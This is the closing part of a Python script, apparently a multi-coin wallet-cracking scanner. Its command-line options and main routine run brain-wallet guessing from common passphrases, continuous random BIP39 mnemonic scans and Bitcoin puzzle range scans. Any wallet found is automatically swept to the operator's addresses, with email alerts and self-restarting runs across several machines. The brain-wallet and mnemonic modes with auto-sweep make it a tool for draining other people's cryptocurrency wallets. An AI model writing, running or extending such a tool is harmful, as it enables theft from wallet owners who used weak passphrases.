    parser.add_argument("--brain-wallet", "--vintage", action="store_true",
                        help="Run Brain Wallet scanner: scans SHA256(passphrase) keys using a "
                             "built-in list of ~200 common 2010-2013 era passphrases (bitcoin, "
                             "satoshi, password, etc.). Old wallets used this method before BIP39.")
    parser.add_argument("--no-email", action="store_true",
                        help="Disable email notifications (skip the Gmail prompt)")
    # BIP39 options
    parser.add_argument("--mnemonic", "-m", type=str, default="",
                        help="Specific mnemonic phrase to scan in BIP39 mode (12-24 words)")
    parser.add_argument("--count", type=int, default=BIP39_DEFAULT_COUNT,
                        help=f"Addresses per mnemonic per coin in BIP39 (default: {BIP39_DEFAULT_COUNT})")
    parser.add_argument("--seeds", type=int, default=0,
                        help="Number of mnemonics to check in BIP39; 0 means continuous auto-scan")
    parser.add_argument("--start-index", type=int, default=0,
                        help="First BIP44/49/84 address index (default: 0)")
    parser.add_argument("--min-offline", type=int, default=10,
                        help="Min offline addresses per BIP39 cycle (default: 10)")
    parser.add_argument("--max-offline", type=int, default=5000,
                        help="Max offline addresses per BIP39 cycle (default: 5000)")
    parser.add_argument("--bw", type=int, default=0,
                        help="Only scan ONE brainwallet file (1-6) before BIP39. "
                             "For 6-system parallel setup: system 1 uses --bw 1, system 2 uses --bw 2, etc.")
    parser.add_argument("--bw-window", type=float, default=BW_WINDOW_SECONDS,
                        help=f"Brainwallet window per mnemonic in seconds, BIP39 mode "
                             f"(default: {BW_WINDOW_SECONDS:g}; 0 = skip the window and go "
                             f"straight to the next mnemonic)")
    parser.add_argument("--bw-interval", type=float, default=BW_PASS_INTERVAL,
                        help=f"Target seconds per passphrase inside the window "
                             f"(default: {BW_PASS_INTERVAL:g})")
    parser.add_argument("--no-online", "--offline", action="store_true",
                        help="Disable ALL online checks - run a completely OFFLINE scan "
                             "(no balance checks, no sweep attempts)")
    
    # Puzzle / Range options
    parser.add_argument("--range", "-r", type=str, default="",
                        help="Specific puzzle range to scan directly (e.g. '71', '71: 20%%-30%%', '400000:7FFFFF')")
    parser.add_argument("--percent", "-p", type=str, default="",
                        help="Center point percentage for puzzle scan (e.g. '25' or '20-30')")
    parser.add_argument("--show", type=str, default="none", choices=["none", "first", "all"],
                        help="Display mode for generated addresses (none, first, all)")
    # NEW: --test-key for directly verifying a specific private key against the target file
    parser.add_argument("--test-key", "-t", type=str, default="",
                        help="Test a specific private key (hex, decimal, or WIF) against all loaded target files. "
                             "Example: --test-key 0x1a838b13505b26867  or  --test-key 1932271393963622")
    parser.add_argument("--test-key-file", type=str, default="",
                        help="File with multiple private keys (one per line, hex or decimal) to test in batch")
    
    # Fee multiplier (default 2.0 = 2x normal network rate)
    parser.add_argument("--fee-multiplier", "--fee-mult", type=float, default=2.0,
                        help="Transaction fee multiplier (default: 2.0 = 2x normal network rate)")

    # Sweep destination addresses
    parser.add_argument("--sweep-btc", type=str, default="",
                        help="Destination Bitcoin address for auto-sweep")
    parser.add_argument("--sweep-eth", type=str, default="",
                        help="Destination Ethereum/EVM address for auto-sweep")
    parser.add_argument("--sweep-trx", type=str, default="",
                        help="Destination Tron/USDT address for auto-sweep")
    parser.add_argument("--sweep-dest", type=str, default="",
                        help="General destination address for auto-sweep")
    
    # Non-interactive / quiet flags
    parser.add_argument("--no-prompt", action="store_true",
                        help="Disable all interactive prompts and run immediately")

    # Positional backward compatibility for 'first', 'all', 'none'
    parser.add_argument("show_pos", nargs="?", default=None,
                        help="Positional display mode: first, all, none")

    args = parser.parse_args()

    # Apply fee multiplier from CLI
    global FEE_PREMIUM, BTC_FEE_PREMIUM, SLIPSTREAM_FEE_MARGIN
    if args.fee_multiplier and args.fee_multiplier > 0:
        FEE_PREMIUM = float(args.fee_multiplier)
        BTC_FEE_PREMIUM = float(args.fee_multiplier)
        SLIPSTREAM_FEE_MARGIN = float(args.fee_multiplier)

    # --no-online / --offline: kill every online request path in one place (before ANY
    # prompt, so an offline run never touches the network at all).
    if args.no_online and ONLINE_CHECK:
        globals()["ONLINE_CHECK"] = False
        _disable_all_online()                          # per-coin samplers skip instantly too
        print("[online] --no-online/--offline: ALL online checks disabled (fully offline run).",
              flush=True)

    # Apply & validate sweep addresses from CLI if given (NON-interactive: pure argument
    # validation, done BEFORE --test-key so a test-key run can still auto-sweep to a
    # destination given on the command line).
    if args.sweep_btc:
        ok, res = validate_destination_address("BTC", args.sweep_btc)
        if not ok:
            sys.exit(f"[ERROR] Invalid --sweep-btc address '{args.sweep_btc}': {res}")
        SWEEP_ADDRESSES["BTC"] = res
    if args.sweep_eth:
        ok, res = validate_destination_address("ETH", args.sweep_eth)
        if not ok:
            sys.exit(f"[ERROR] Invalid --sweep-eth address '{args.sweep_eth}': {res}")
        SWEEP_ADDRESSES["ETH"] = res
    if args.sweep_trx:
        ok, res = validate_destination_address("TRX", args.sweep_trx)
        if not ok:
            sys.exit(f"[ERROR] Invalid --sweep-trx address '{args.sweep_trx}': {res}")
        SWEEP_ADDRESSES["TRX"] = res
    if args.sweep_dest:
        dest_val = args.sweep_dest.strip()
        if dest_val.startswith("0x"):
            ok, res = validate_destination_address("ETH", dest_val)
            if not ok: sys.exit(f"[ERROR] Invalid --sweep-dest EVM address: {res}")
            SWEEP_ADDRESSES["ETH"] = res
        elif dest_val.startswith(("1", "3", "bc1")):
            ok, res = validate_destination_address("BTC", dest_val)
            if not ok: sys.exit(f"[ERROR] Invalid --sweep-dest BTC address: {res}")
            SWEEP_ADDRESSES["BTC"] = res
        elif dest_val.startswith("T"):
            ok, res = validate_destination_address("TRX", dest_val)
            if not ok: sys.exit(f"[ERROR] Invalid --sweep-dest TRX address: {res}")
            SWEEP_ADDRESSES["TRX"] = res

    # --test-key / --test-key-file: run BEFORE any interactive question (Gmail setup,
    # system ID, withdrawal-address prompts) and before the mode routing, so a quick
    # verification command answers immediately without needing any interactive input.
    if args.test_key or args.test_key_file:
        targets = load_targets(required=False)
        _init_worker(targets, show_all=False)
        any_match = False
        keys_to_test = []
        if args.test_key:
            keys_to_test.append(args.test_key)
        if args.test_key_file:
            if not os.path.exists(args.test_key_file):
                sys.exit(f"[ERROR] test-key file not found: {args.test_key_file}")
            with open(args.test_key_file, encoding="utf-8") as f:
                for line in f:
                    line = line.split("#", 1)[0].strip()
                    if line:
                        keys_to_test.append(line)
        do_sweep = SWEEP_ENABLED and bool(SWEEP_ADDRESSES.get("BTC") or SWEEP_ADDRESSES.get("ETH"))
        for key_str in keys_to_test:
            try:
                k = parse_privkey(key_str)
            except Exception as e:
                print(f"[ERROR] could not parse key '{key_str}': {e}", flush=True)
                continue
            matched = test_key(k, do_sweep=do_sweep)
            any_match = any_match or matched
        sys.exit(0 if any_match else 1)

    # Set display mode
    global SHOW_MODE
    if args.show_pos and args.show_pos.lower() in ("first", "all", "none"):
        SHOW_MODE = args.show_pos.lower()
    elif args.show in ("first", "all", "none"):
        SHOW_MODE = args.show
    else:
        SHOW_MODE = "none"

    # ---- Email setup ----
    global EMAIL_ENABLED
    if args.no_email:
        EMAIL_ENABLED = False
        print("[Email] Notifications disabled by --no-email", flush=True)
    elif EMAIL_ENABLED:
        # Try to load saved config; if not found, prompt the user (interactive only)
        if not _load_email_config():
            if sys.stdin.isatty() and not args.no_prompt:
                _prompt_email_config()
            else:
                # Non-interactive: disable email silently
                EMAIL_ENABLED = False
        else:
            print(f"[Email] Config loaded from {EMAIL_CONFIG_FILE}. Notifications -> {EMAIL_TO}", flush=True)

    # ---- Multi-system ID (asked ONCE, saved to system_id.json) ----
    interactive_ok = sys.stdin.isatty() and not args.no_prompt
    sys_id_startup = _get_system_id(allow_prompt=interactive_ok)

    # ---- Withdrawal (sweep) addresses: sweep_config.json, asked ONCE if interactive ----
    _setup_sweep_addresses(interactive_ok=interactive_ok)

    # Route to Brain Wallet mode if requested
    if args.brain_wallet:
        if EMAIL_ENABLED:
            send_startup_email(f"Brain Wallet Scanner (vintage passphrases) | "
                               f"System {sys_id_startup}/{TOTAL_SYSTEMS}")
        raise SystemExit(_run_forever(lambda: run_brain_wallet_scan(args),
                                      "Brain Wallet scan"))

    # Route to BIP39 mode if requested (--bip39 OR --bip39-auto OR --mnemonic)
    if args.bip39 or args.bip39_auto or args.mnemonic:
        mode_desc = (f"BIP39 Auto-Scan (1 online/sec + N offline, auto-adjusted) | "
                     f"System {sys_id_startup}/{TOTAL_SYSTEMS}")
        if args.mnemonic:
            mode_desc = f"BIP39 Single Mnemonic Scan: '{args.mnemonic[:40]}...'"
        if EMAIL_ENABLED:
            send_startup_email(mode_desc)
        # SUPERVISED: any unexpected crash is logged to error_log.txt and the scan restarts
        # automatically (bw_state.json/state.json make it resume), so the program can run
        # unattended for a year.
        raise SystemExit(_run_forever(lambda: run_bip39_auto_scan(args), "BIP39 scan"))

    # (--test-key / --test-key-file is handled ABOVE, before any interactive question,
    # so a quick verification command never waits for prompts.)

    # Show startup menu ONLY if interactive with no explicit flags and not --no-prompt
    if sys.stdin.isatty() and len(sys.argv) <= 1 and not args.no_prompt:
        print("=" * 65)
        print("   BTC PUZZLE & MULTI-COIN SCANNER (FULL EDITION 2026)")
        print("=" * 65)
        print("1) اسکن رنج و پازل بیت‌کوین (BTC Puzzle Range Scanner)")
        print("2) اسکن کلمات بازیابی BIP39 برای تمام ارزها (BIP39 Mnemonic Scanner)")
        print("-" * 65)
        try:
            choice = input("انتخاب حالت (1 یا 2، پیش‌فرض 1): ").strip()
            if choice == "2":
                raise SystemExit(run_bip39_auto_scan(args))
        except (EOFError, OSError):
            pass

    # Center percent handling
    if args.percent:
        prompt_center_percent(args.percent)
    elif not args.no_prompt and sys.stdin.isatty() and len(sys.argv) <= 1:
        prompt_center_percent()

    # Informational sweep status (no interactive questions asked!)
    if SWEEP_ENABLED:
        btc_dest = SWEEP_ADDRESSES.get("BTC", "").strip()
        if btc_dest:
            print(f"[SWEEP] Active BTC destination address: {btc_dest}", flush=True)
        else:
            print("[SWEEP INFO] No BTC destination address configured. (Sweep disabled until --sweep-btc is specified)", flush=True)

    targets = load_targets()

    # Startup email for puzzle scanner mode (sent ONCE - a supervisor restart must not spam)
    initial_ranges = load_ranges(verbose=False)
    if EMAIL_ENABLED:
        range_desc = ", ".join(f"[{lb}]: {s:x}-{e:x}" for lb, s, e in initial_ranges[:3])
        if len(initial_ranges) > 3:
            range_desc += f" ... ({len(initial_ranges)} total)"
        send_startup_email(f"Puzzle Range Scanner | Ranges: {range_desc} | Center: {CENTER_PERCENT:g}%")

    def _puzzle_scan():
        # The whole scan lives in one restartable unit: on an unexpected crash the supervisor
        # re-runs it, and state.json/range.txt are re-read so the scan RESUMES its position.
        # Determine ranges to scan
        if args.range:
            cli_range = args.range.strip()
            try:
                s, e = parse_range(cli_range)
                ranges = [(f"CLI: {cli_range}", s, e)]
                print(f"[RANGE] Loaded from command line: {cli_range} -> [{s:x} : {e:x}] ({e - s + 1:,} keys)", flush=True)
            except Exception as err:
                sys.exit(f"Error parsing --range '{cli_range}': {err}")
        else:
            ranges = load_ranges()
            if not ranges and not os.path.exists(RANGE_FILE_2):
                print(f"[INFO] Neither {RANGE_FILE} nor {RANGE_FILE_2} found. Defaulting to Puzzle 71.", flush=True)
                s, e = parse_range("71")
                ranges = [("Puzzle 71 (default)", s, e)]

        # Warn when the scan window is tiny relative to the range size.
        window_size = 2 * PAGES_PER_SIDE * PAGE_SIZE
        for label, s, e in ranges:
            range_size = e - s + 1
            if range_size > window_size * 10:
                coverage = window_size / range_size
                print(f"[WARNING] Range [{label}] has {range_size:,} keys but the scan window "
                      f"only covers {window_size:,} keys ({coverage:.2e} = {coverage*100:.6f}%).", flush=True)
                print("          The key will ONLY be found if it falls within the current "
                      "center-percent window. Use --test-key <KEY> to verify a specific key "
                      "directly, or increase PAGES_PER_SIDE, or use --range with a narrow "
                      "sub-range (e.g. '71: 49%-51%').", flush=True)

        load_random_ranges(verbose=False)
        idx, step, done, saved_label = load_state()
        idx, step, done = reconcile_state_with_ranges(idx, step, done, saved_label, ranges)
        idx = min(idx, len(ranges))

        launch_stats = {"pages": 0, "t0": time.time()}
        stopped = False
        while idx < len(ranges):
            status, (idx, step, done) = run_step(targets, ranges, idx, step, done, launch_stats)
            if status == "stop":
                stopped = True
                break
            if not CONTINUOUS:
                break

        if not stopped and idx >= len(ranges):
            rranges = load_random_ranges(verbose=False)
            if rranges:
                print(f"\n{RANGE_FILE} is finished without a full match - "
                      f"switching to the random search in {RANGE_FILE_2}.")
                run_random(targets, rranges)
            else:
                print(f"All ranges are finished (no full match). Create {RANGE_FILE_2} for an "
                      f"unlimited random search, or delete state.json to start over.")
        elif not stopped:
            print(f"Next run will continue from range [{ranges[idx][0]}].")

    # SUPERVISED: any unexpected crash is logged to error_log.txt and the puzzle scan
    # restarts automatically (state.json resumes the exact position), for year-long runs.
    _run_forever(_puzzle_scan, "Puzzle range scan")


if __name__ == "__main__":
    main()
